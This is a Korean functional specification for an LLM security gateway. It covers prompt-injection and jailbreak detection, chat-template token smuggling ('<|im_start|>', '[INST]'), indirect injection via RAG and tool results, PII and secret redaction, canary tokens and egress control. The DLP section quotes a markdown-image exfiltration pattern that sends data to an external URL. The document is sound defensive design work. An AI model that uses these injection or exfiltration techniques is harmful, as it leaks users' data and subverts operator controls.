# 02. 기능 명세

## 1. Inbound Guard (공격 차단)

| 계층 | 기능 | 구현 |
|---|---|---|
| L0 전송 | TLS 종단, mTLS 옵션, 본문 크기·토큰 수·헤더 제한, slowloris 방어 | `rustls`, `tower::limit`, timeout |
| L1 인증·남용 | API Key/JWT, 키별·IP별 rate limit, 토큰 예산(일일 쿼터), 동시성 제한 | `governor`, `jsonwebtoken` |
| L2 정규화 | 유니코드 NFKC, 제로폭 문자·호모글리프 제거, base64/hex/rot13/URL 인코딩 디코드 후 재검사, 한글 자모 재조합, 메시지 role 검증 | `unicode-normalization` |
| L3 룰 탐지 | 인젝션·탈옥 시그니처(한/영 변형), 시스템 프롬프트 추출 시도, 채팅 템플릿 특수 토큰 주입(`<\|im_start\|>`, `[INST]` 등) | `aho-corasick`, `regex` (RegexSet) |
| L4 ML 분류기 | 프롬프트 인젝션 분류 모델을 ONNX로 로컬 추론 | `ort` (ONNX Runtime) |
| L5 (옵션) LLM 판정 | 점수가 애매한 구간만 경량 로컬 LLM에 판정 요청 | 비동기, 타임아웃 시 정책에 따라 처리 |
| 간접 인젝션 | RAG 문서나 툴 결과(`role: tool`)에도 같은 탐지기 적용 | Stage 구분 |
| Tool-call Guard | 모델이 요청한 function call을 allowlist와 인자 스키마로 검증 | JSON Schema 검증 |

**점수 합산**: 각 탐지기는 `Finding { score, category, evidence }`를 냅니다. Policy Engine이 가중합을 내고 임계값에 따라 액션을 고릅니다.

| 점수 | 액션 |
|---|---|
| `< 0.4` | 통과 |
| `0.4 ~ 0.7` | 통과 + 경고 이벤트 |
| `0.7 ~ 0.9` | 차단 |
| `≥ 0.9` | 차단 + 격리 |

## 2. Response DLP (응답 유출 차단)

- **한국형 PII**: 주민등록번호·외국인등록번호(체크섬 검증), 휴대폰, 계좌번호, 사업자등록번호, 여권·운전면허번호, 카드번호(Luhn 검증), 이메일
- **시크릿**: AWS/GCP 키, private key 블록, JWT, DB 접속 문자열, 고엔트로피 문자열
- **Canary 토큰**: 시스템 프롬프트와 RAG 기밀 문서에 랜덤 canary 문자열을 심어 두고, 응답에 나타나면 즉시 차단하고 Critical 알림을 보냅니다.
- **요청-응답 상관 검사**: 요청에 없던 PII가 응답에 대량으로 나타나면 가중치를 높입니다.
- **마크다운 exfil 차단**: `![](https://외부/?d=데이터)` 같은 이미지·링크 렌더링을 통한 유출을 막고 출력 URL을 allowlist로 제한합니다.
- **액션**: `redact`(마스킹), `block`(응답 차단 후 안내 메시지), `alert-only`
- **스트리밍 처리**: SSE 청크 경계에 걸친 패턴을 잡기 위해 hold-back 버퍼(최근 N자, 기본 64자)를 둡니다. 버퍼를 넘어 확정된 부분만 클라이언트로 흘려보냅니다.

## 3. Egress Guard (자동 유출 차단)

1. **Forward proxy 리스너**(HTTP CONNECT): LLM 서버, 툴 실행기, 플러그인의 모든 외부 통신은 이 리스너를 거쳐야만 나갈 수 있습니다.
2. **도메인·IP allowlist**: 기본은 전부 차단, 필요한 곳만 허용합니다.
3. **요청 컨텍스트 바인딩**: 툴 호출용 외부 통신은 진행 중인 사용자 요청 ID와 툴 호출 승인 토큰이 있을 때만 허용합니다. 활성 요청 없이 발생한 아웃바운드는 무조건 차단하고 Critical 알림을 보냅니다.
4. **SNI/Host 불일치, DNS 터널링 탐지**: 내장 DNS 리졸버를 거치게 하고 비정상적인 서브도메인이나 질의 빈도를 탐지합니다.
5. **Unsolicited 응답 차단**: 업스트림 응답이 Shield가 발급한 request-id와 매칭되지 않으면 버립니다.
6. **배포 가이드**: nftables/iptables 룰 템플릿, K8s NetworkPolicy 예시를 제공합니다.

## 4. 알림과 히스토리

[04. 알림과 히스토리](04-notification-history.md) 참고.

## 5. 자동 차단

[06. 자동 차단](06-auto-block.md) 참고.

## 6. 운영 기능

- **Hot reload**: 룰과 정책 YAML을 재시작 없이 반영합니다(`arc-swap` + 파일 watch).
- **Shadow mode**: 차단하지 않고 탐지·기록만 하는 모드입니다. 도입 초기 오탐 튜닝용입니다.
- **장애 정책**: 탐지기 오류나 타임아웃 시 `fail-closed`(기본) 또는 `fail-open`.
- **관리 API**: 차단 이력 조회, 차단 해제, 룰 테스트(`POST /admin/test`), `/healthz`, `/metrics`. localhost 또는 mTLS 전용 포트에서만 열립니다.
